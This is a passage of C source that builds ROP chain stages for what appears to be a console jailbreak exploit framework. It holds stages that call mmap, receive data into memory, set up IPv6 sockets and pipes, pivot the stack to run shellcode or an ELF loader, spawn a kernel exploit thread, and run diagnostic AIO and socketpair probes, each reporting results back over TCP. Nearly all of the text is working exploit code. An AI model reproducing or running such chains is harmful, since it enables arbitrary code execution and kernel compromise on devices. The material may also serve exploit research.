    bp_rop_pop_rdi(r, name_buf);
    bp_rop_pop_rsi(r, size);
    bp_rop_pop_rdx(r, 7);
    bp_rop_pop_rcx(r, 0);
    bp_rop_qw(r, bp_rop_lk(r, LK->clean_syscall));
    bp_rop_pop_rdi(r, result); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot, result);
    RELOAD();
    DONE();
}

STAGE(mmap_fd, uint64_t size, int fd, int prot, int flags) {
    NEWROP();
    uint64_t S = c->SCRATCH, result = S + 0x1E00;
    bp_rop_align(r);
    bp_rop_set_r8(r, (uint32_t)fd);
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rsi(r, size);
    bp_rop_pop_rdx(r, prot);
    bp_rop_pop_rcx(r, flags);
    bp_rop_call_lk(r, LK->mmap);
    bp_rop_pop_rdi(r, result); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot, result);
    RELOAD();
    DONE();
}

STAGE(recv_into, uint64_t dest_addr, uint64_t size) {
    NEWROP();
    uint64_t S = c->SCRATCH, CONN_FD = c->CONN_FD_LOC;
    bp_rop_align(r);
    size_t mcpy_dst = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rsi(r, CONN_FD);
    bp_rop_pop_rdx(r, 8);
    bp_rop_call_n(r, SN->plt_memcpy);
    bp_rop_align(r);
    bp_rop_set_r8(r, 0);
    bp_rop_pop_rax(r, 0x1D);
    size_t recv_fd = bp_rop_target(r);
    bp_rop_pop_rdi(r, 0);
    bp_rop_pop_rsi(r, dest_addr);
    bp_rop_pop_rdx(r, size);
    bp_rop_pop_rcx(r, 0x40);
    bp_rop_qw(r, bp_rop_lk(r, LK->clean_syscall));
    bp_rop_pop_rdi(r, S + 0x1F20); bp_rop_store(r);
    bp_rop_set(r, mcpy_dst, bp_rop_addr(r, recv_fd));
    size_t buf_slot = bp_rop_tcp_send(r, 4);
    bp_rop_set(r, buf_slot, S + 0x1F20);
    RELOAD();
    DONE();
}

STAGE(socket_ipv6_pair) {
    NEWROP();
    uint64_t S = c->SCRATCH, result = S + 0x1F00;
    bp_rop_align(r);
    bp_rop_pop_rdi(r, 28); bp_rop_pop_rsi(r, 2); bp_rop_pop_rdx(r, 0);
    bp_rop_call_lk(r, LK->socket);
    bp_rop_pop_rdi(r, result); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_pop_rdi(r, 28); bp_rop_pop_rsi(r, 2); bp_rop_pop_rdx(r, 0);
    bp_rop_call_lk(r, LK->socket);
    bp_rop_pop_rdi(r, result + 4); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot, result);
    RELOAD();
    DONE();
}

STAGE(setsockopt_ipv6, int fd0, int fd1) {
    NEWROP();
    uint64_t S = c->SCRATCH, result = S + 0x1F00, cmsghdr_buf = S + 0x1D00, pktinfo_buf = S + 0x1D20;
    bp_rop_pop_rax(r, 0x14);
    bp_rop_pop_rdi(r, cmsghdr_buf); bp_rop_store(r);
    bp_rop_pop_rax(r, 41);
    bp_rop_pop_rdi(r, cmsghdr_buf + 4); bp_rop_store(r);
    bp_rop_pop_rax(r, 61);
    bp_rop_pop_rdi(r, cmsghdr_buf + 8); bp_rop_store(r);
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, cmsghdr_buf + 12); bp_rop_store(r);
    bp_rop_pop_rdi(r, cmsghdr_buf + 16); bp_rop_store(r);
    bp_rop_pop_rdi(r, cmsghdr_buf + 20); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_set_r8(r, 0x18);
    bp_rop_pop_rdi(r, (uint32_t)fd0);
    bp_rop_pop_rsi(r, 41);
    bp_rop_pop_rdx(r, 25);
    bp_rop_pop_rcx(r, cmsghdr_buf);
    bp_rop_call_lk(r, LK->setsockopt);
    bp_rop_pop_rdi(r, result); bp_rop_store(r);
    bp_rop_pop_rax(r, 0);
    for (int i = 0; i < 0x14; i += 8) { bp_rop_pop_rdi(r, pktinfo_buf + i); bp_rop_store(r); }
    bp_rop_align(r);
    bp_rop_set_r8(r, 0x14);
    bp_rop_pop_rdi(r, (uint32_t)fd1);
    bp_rop_pop_rsi(r, 41);
    bp_rop_pop_rdx(r, 46);
    bp_rop_pop_rcx(r, pktinfo_buf);
    bp_rop_call_lk(r, LK->setsockopt);
    bp_rop_pop_rdi(r, result + 4); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot, result);
    RELOAD();
    DONE();
}

STAGE(create_single_pipe) {
    NEWROP();
    uint64_t S = c->SCRATCH, pipe_buf = S + 0x1D00, result = S + 0x1F00;
    bp_rop_align(r);
    bp_rop_pop_rdi(r, pipe_buf); bp_rop_pop_rsi(r, 0);
    bp_rop_call_lk(r, LK->pipe2);
    bp_rop_align(r);
    bp_rop_pop_rdi(r, result); bp_rop_pop_rsi(r, pipe_buf); bp_rop_pop_rdx(r, 8);
    bp_rop_call_n(r, SN->plt_memcpy);
    size_t buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot, result);
    RELOAD();
    DONE();
}

STAGE(call_elfldr, uint64_t entry, uint32_t rw0, uint32_t rw1, uint32_t rwpipe0,
      uint32_t rwpipe1, uint64_t pipe_f_data, uint64_t kernel_data_base,
      uint64_t dlsym_addr) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    uint64_t result_addr = S + 0x1F00, PIVOT_FWD = S + 0x1C00, PIVOT_RET = S + 0x1C40;
    uint64_t NST = S + 0x1B00; NST = (NST & ~0xFULL) | 8;
    uint64_t args_buf = S + 0x1D20, rwpipe_buf = S + 0x1D80, rwpair_buf = S + 0x1D90,
             payloadout = S + 0x1DA0;
    bp_rop_pop_rax(r, (uint64_t)rwpipe0 | ((uint64_t)rwpipe1 << 32));
    bp_rop_pop_rdi(r, rwpipe_buf); bp_rop_store(r);
    bp_rop_pop_rax(r, (uint64_t)rw0 | ((uint64_t)rw1 << 32));
    bp_rop_pop_rdi(r, rwpair_buf); bp_rop_store(r);
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, payloadout); bp_rop_store(r);
    bp_rop_pop_rax(r, dlsym_addr ? dlsym_addr : bp_rop_lk(r, LK->kernel_dlsym));
    bp_rop_pop_rdi(r, args_buf + 0x00); bp_rop_store(r);
    bp_rop_pop_rax(r, rwpipe_buf);
    bp_rop_pop_rdi(r, args_buf + 0x08); bp_rop_store(r);
    bp_rop_pop_rax(r, rwpair_buf);
    bp_rop_pop_rdi(r, args_buf + 0x10); bp_rop_store(r);
    bp_rop_pop_rax(r, pipe_f_data);
    bp_rop_pop_rdi(r, args_buf + 0x18); bp_rop_store(r);
    bp_rop_pop_rax(r, kernel_data_base);
    bp_rop_pop_rdi(r, args_buf + 0x20); bp_rop_store(r);
    bp_rop_pop_rax(r, payloadout);
    bp_rop_pop_rdi(r, args_buf + 0x28); bp_rop_store(r);
    bp_rop_pop_rax(r, args_buf);
    bp_rop_pop_rdi(r, NST + 0x00); bp_rop_store(r);
    bp_rop_pop_rax(r, entry);
    bp_rop_pop_rdi(r, NST + 0x08); bp_rop_store(r);
    bp_rop_pop_rax(r, bp_rop_lc(r, LC_->pop_rdi));
    bp_rop_pop_rdi(r, NST + 0x10); bp_rop_store(r);
    bp_rop_pop_rax(r, PIVOT_RET);
    bp_rop_pop_rdi(r, NST + 0x18); bp_rop_store(r);
    bp_rop_pop_rax(r, bp_rop_lc(r, LC_->pivot));
    bp_rop_pop_rdi(r, NST + 0x20); bp_rop_store(r);
    bp_rop_pop_rax(r, NST);
    bp_rop_pop_rdi(r, PIVOT_FWD + 0x38); bp_rop_store(r);
    size_t cont_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, PIVOT_RET + 0x38); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_pop_rdi(r, PIVOT_FWD);
    bp_rop_pivot(r);
    size_t chain_cont = bp_rop_pos(r);
    bp_rop_qw(r, result_addr);
    bp_rop_qw(r, bp_rop_lc(r, LC_->store));
    size_t buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot, result_addr);
    RELOAD();
    bp_rop_set(r, cont_slot, bp_rop_addr(r, chain_cont));
    DONE();
}

STAGE(call_shellcode, uint64_t entry, uint64_t args_addr, uint64_t result_offset,
      uint64_t result_size, uint64_t stack_top) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    uint64_t result_addr = S + 0x1F00, PIVOT_FWD = S + 0x1C00, PIVOT_RET = S + 0x1C40;
    uint64_t NST = stack_top ? (stack_top - 0x100) : (S + 0x1B00);
    NST = (NST & ~0xFULL) | 8;
    bp_rop_pop_rax(r, args_addr);
    bp_rop_pop_rdi(r, NST + 0x00); bp_rop_store(r);
    bp_rop_pop_rax(r, entry);
    bp_rop_pop_rdi(r, NST + 0x08); bp_rop_store(r);
    bp_rop_pop_rax(r, bp_rop_lc(r, LC_->pop_rdi));
    bp_rop_pop_rdi(r, NST + 0x10); bp_rop_store(r);
    bp_rop_pop_rax(r, PIVOT_RET);
    bp_rop_pop_rdi(r, NST + 0x18); bp_rop_store(r);
    bp_rop_pop_rax(r, bp_rop_lc(r, LC_->pivot));
    bp_rop_pop_rdi(r, NST + 0x20); bp_rop_store(r);
    bp_rop_pop_rax(r, NST);
    bp_rop_pop_rdi(r, PIVOT_FWD + 0x38); bp_rop_store(r);
    size_t cont_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, PIVOT_RET + 0x38); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_pop_rdi(r, PIVOT_FWD);
    bp_rop_pivot(r);
    size_t chain_cont = bp_rop_pos(r);
    bp_rop_qw(r, result_addr);
    bp_rop_qw(r, bp_rop_lc(r, LC_->store));
    size_t buf_slot = bp_rop_tcp_send(r, result_size);
    bp_rop_set(r, buf_slot, args_addr + result_offset);
    RELOAD();
    bp_rop_set(r, cont_slot, bp_rop_addr(r, chain_cont));
    DONE();
}

STAGE(kexp_spawn, uint64_t entry, uint32_t master_rd, uint32_t master_wr,
      uint32_t victim_rd, uint32_t victim_wr, uint64_t allproc_addr,
      uint64_t elfldr_addr, uint64_t elfldr_size) {
    NEWROP();
    uint64_t S = c->SCRATCH, args_buf = S + 0x1D20, pthread_out = S + 0x1E00, result = S + 0x1F00;
    bp_rop_pop_rax(r, (uint64_t)master_rd | ((uint64_t)master_wr << 32));
    bp_rop_pop_rdi(r, args_buf + 0x00); bp_rop_store(r);
    bp_rop_pop_rax(r, (uint64_t)victim_rd | ((uint64_t)victim_wr << 32));
    bp_rop_pop_rdi(r, args_buf + 0x08); bp_rop_store(r);
    bp_rop_pop_rax(r, allproc_addr);
    bp_rop_pop_rdi(r, args_buf + 0x10); bp_rop_store(r);
    bp_rop_pop_rax(r, elfldr_addr);
    bp_rop_pop_rdi(r, args_buf + 0x18); bp_rop_store(r);
    bp_rop_pop_rax(r, elfldr_size);
    bp_rop_pop_rdi(r, args_buf + 0x20); bp_rop_store(r);
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, pthread_out); bp_rop_store(r);
    bp_rop_pop_rdi(r, pthread_out + 8); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_set_r8(r, 0);
    bp_rop_pop_rdi(r, pthread_out);
    bp_rop_pop_rsi(r, 0);
    bp_rop_pop_rdx(r, entry);
    bp_rop_pop_rcx(r, args_buf);
    bp_rop_qw(r, bp_rop_n(r, SN->plt_pthread_create));
    bp_rop_pop_rdi(r, result); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot, result);
    size_t buf_slot2 = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot2, pthread_out);
    RELOAD();
    DONE();
}

STAGE(kexp_join, uint64_t pthread_handle) {
    NEWROP();
    uint64_t S = c->SCRATCH, ret_buf = S + 0x1E00, result = S + 0x1F00;
    bp_rop_pop_rax(r, 0);
    bp_rop_pop_rdi(r, ret_buf); bp_rop_store(r);
    bp_rop_pop_rdi(r, ret_buf + 8); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_pop_rdi(r, pthread_handle);
    bp_rop_pop_rsi(r, ret_buf);
    bp_rop_qw(r, bp_rop_n(r, SN->plt_pthread_join));
    bp_rop_pop_rdi(r, result); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot, result);
    RELOAD();
    DONE();
}

STAGE(done, const char *msg, int halt) {
    NEWROP();
    uint64_t S = c->SCRATCH;
    uint64_t LOAD = bp_rop_lc(r, LC_->load_rdi);
    bp_rop_align(r);
    size_t m0 = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0);
    bp_rop_call_n(r, SN->sendnotif);
    bp_rop_pop_rax(r, 0x444F4E45);
    bp_rop_pop_rdi(r, S + 0x1F00); bp_rop_store(r);
    size_t buf_slot = bp_rop_tcp_send(r, 4);
    bp_rop_set(r, buf_slot, S + 0x1F00);
    bp_rop_pop_rdi(r, c->CONN_FD_LOC);
    bp_rop_qw(r, LOAD);
    size_t close_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_store(r);
    bp_rop_align(r);
    bp_rop_set(r, close_slot, bp_rop_addr(r, bp_rop_pos(r) + 8));
    bp_rop_pop_rdi(r, 0);
    bp_rop_call_lk(r, LK->close);
    if (halt) {
        if (strcmp(c->fw_str, "13.20") != 0) bp_rop_repair_net_state(r);
        bp_rop_halt(r);
    } else {
        bp_rop_exit_thread_clean(r);
    }
    size_t msg_off; place_cstr(r, msg, &msg_off);
    bp_rop_set(r, m0, bp_rop_addr(r, msg_off));
    DONE();
}

STAGE(diag, const char *test_name) {
    NEWROP();
    uint64_t S = c->SCRATCH, result_buf = S + 0x1F00;
    bp_rop_phase0(r);
    bp_rop_nop(r);
    size_t diag_msg_slot = bp_rop_pos(r) + 8;
    bp_rop_pop_rdi(r, 0); bp_rop_call_n(r, SN->sendnotif);
    uint64_t LOAD = bp_rop_lc(r, LC_->load_rdi);
    if (strcmp(test_name, "ping") == 0) {
        bp_rop_pop_rax(r, 0xDEAD0001);
        bp_rop_pop_rdi(r, result_buf); bp_rop_store(r);
        bp_rop_pop_rax(r, 0xCAFE0001);
        bp_rop_pop_rdi(r, result_buf + 4); bp_rop_store(r);
    } else if (strcmp(test_name, "socketpair") == 0) {
        uint64_t pair_addr = S + 0x100;
        bp_rop_align(r);
        bp_rop_pop_rdi(r, BP_AF_UNIX); bp_rop_pop_rsi(r, BP_SOCK_STREAM);
        bp_rop_pop_rdx(r, 0); bp_rop_pop_rcx(r, pair_addr);
        bp_rop_call_lk(r, LK->socketpair);
        bp_rop_pop_rdi(r, result_buf); bp_rop_store(r);
        bp_rop_pop_rdi(r, pair_addr); bp_rop_qw(r, LOAD);
        bp_rop_pop_rdi(r, result_buf + 4); bp_rop_store(r);
    } else if (strcmp(test_name, "aio_submit") == 0) {
        uint64_t pair_addr = S + 0x100, req_buf = S + 0x200, sink_buf = S + 0x300, id_out = S + 0x400;
        bp_rop_align(r);
        bp_rop_pop_rdi(r, BP_AF_UNIX); bp_rop_pop_rsi(r, BP_SOCK_STREAM);
        bp_rop_pop_rdx(r, 0); bp_rop_pop_rcx(r, pair_addr);
        bp_rop_call_lk(r, LK->socketpair);
        bp_rop_pop_rax(r, 0); bp_rop_pop_rdi(r, req_buf); bp_rop_store(r);
        bp_rop_pop_rax(r, 1); bp_rop_pop_rdi(r, req_buf + 0x08); bp_rop_store(r);
        bp_rop_pop_rax(r, sink_buf); bp_rop_pop_rdi(r, req_buf + 0x10); bp_rop_store(r);
        bp_rop_pop_rax(r, 0); bp_rop_pop_rdi(r, req_buf + 0x18); bp_rop_store(r);
        bp_rop_pop_rdi(r, pair_addr); bp_rop_qw(r, LOAD);
        bp_rop_pop_rdi(r, req_buf + 0x20); bp_rop_store(r);
        bp_rop_align(r);
        bp_rop_pop_rdi(r, req_buf); bp_rop_pop_rsi(r, 1);
        bp_rop_pop_rdx(r, 3); bp_rop_pop_rcx(r, id_out);
        bp_rop_call_lk(r, LK->aio_submit_read);
        bp_rop_pop_rdi(r, result_buf); bp_rop_store(r);
        bp_rop_pop_rdi(r, id_out); bp_rop_qw(r, LOAD);
        bp_rop_pop_rdi(r, result_buf + 4); bp_rop_store(r);
    } else if (strcmp(test_name, "aio_poll") == 0) {
        uint64_t pair_addr = S + 0x100, req_buf = S + 0x200, sink_buf = S + 0x300,
                 id_out = S + 0x400, states_buf = S + 0x410;
        bp_rop_align(r);
        bp_rop_pop_rdi(r, BP_AF_UNIX); bp_rop_pop_rsi(r, BP_SOCK_STREAM);
        bp_rop_pop_rdx(r, 0); bp_rop_pop_rcx(r, pair_addr);
        bp_rop_call_lk(r, LK->socketpair);
        bp_rop_pop_rax(r, 0); bp_rop_pop_rdi(r, req_buf); bp_rop_store(r);
        bp_rop_pop_rax(r, 1); bp_rop_pop_rdi(r, req_buf + 0x08); bp_rop_store(r);
        bp_rop_pop_rax(r, sink_buf); bp_rop_pop_rdi(r, req_buf + 0x10); bp_rop_store(r);
        bp_rop_pop_rax(r, 0); bp_rop_pop_rdi(r, req_buf + 0x18); bp_rop_store(r);
        bp_rop_pop_rdi(r, pair_addr); bp_rop_qw(r, LOAD);
        bp_rop_pop_rdi(r, req_buf + 0x20); bp_rop_store(r);
        bp_rop_align(r);
        bp_rop_pop_rdi(r, req_buf); bp_rop_pop_rsi(r, 1);
        bp_rop_pop_rdx(r, 3); bp_rop_pop_rcx(r, id_out);
        bp_rop_call_lk(r, LK->aio_submit_read);
        bp_rop_sleep(r, 200000);
        bp_rop_align(r);
        bp_rop_pop_rdi(r, id_out); bp_rop_pop_rsi(r, 1);
        bp_rop_pop_rdx(r, states_buf);
        bp_rop_call_lk(r, LK->aio_multi_poll);
        bp_rop_pop_rdi(r, states_buf); bp_rop_qw(r, LOAD);
        bp_rop_pop_rdi(r, result_buf); bp_rop_store(r);
        bp_rop_pop_rdi(r, id_out); bp_rop_qw(r, LOAD);
        bp_rop_pop_rdi(r, result_buf + 4); bp_rop_store(r);
    } else if (strcmp(test_name, "setup_mini") == 0) {
        int n = 2;
        for (int i = 0; i < n; i++)
            emit_socketpair_aio(r, S + 0x100 + i * 8, S + 0x200, S + 0x300, S + 0x400 + i * 4);
        bp_rop_sleep(r, 200000);
        bp_rop_align(r);
        bp_rop_pop_rdi(r, S + 0x400); bp_rop_pop_rsi(r, n);
        bp_rop_pop_rdx(r, S + 0x410);
        bp_rop_call_lk(r, LK->aio_multi_poll);
        bp_rop_pop_rdi(r, S + 0x410); bp_rop_qw(r, LOAD);
        bp_rop_pop_rdi(r, result_buf); bp_rop_store(r);
        bp_rop_pop_rdi(r, S + 0x400); bp_rop_qw(r, LOAD);
        bp_rop_pop_rdi(r, result_buf + 4); bp_rop_store(r);
    } else if (strcmp(test_name, "getpid") == 0) {
        bp_rop_call_lk(r, LK->getpid);
        bp_rop_pop_rdi(r, result_buf + 4); bp_rop_store(r);
        bp_rop_pop_rax(r, 0);
        bp_rop_pop_rdi(r, result_buf); bp_rop_store(r);
    }
    size_t buf_slot = bp_rop_tcp_send(r, 8);
    bp_rop_set(r, buf_slot, result_buf);
    bp_rop_sleep(r, 100000);
    RELOAD();
    char dmsg[64];
    int dl = 0; const char *pfx = "DIAG:";
    while (pfx[dl]) { dmsg[dl] = pfx[dl]; dl++; }
    for (const char *p = test_name; *p; p++) dmsg[dl++] = *p;
    dmsg[dl++] = '\0';
    size_t diag_msg_off = bp_rop_place(r, dmsg, dl);
    bp_rop_set(r, diag_msg_slot, bp_rop_addr(r, diag_msg_off));
    DONE();
}
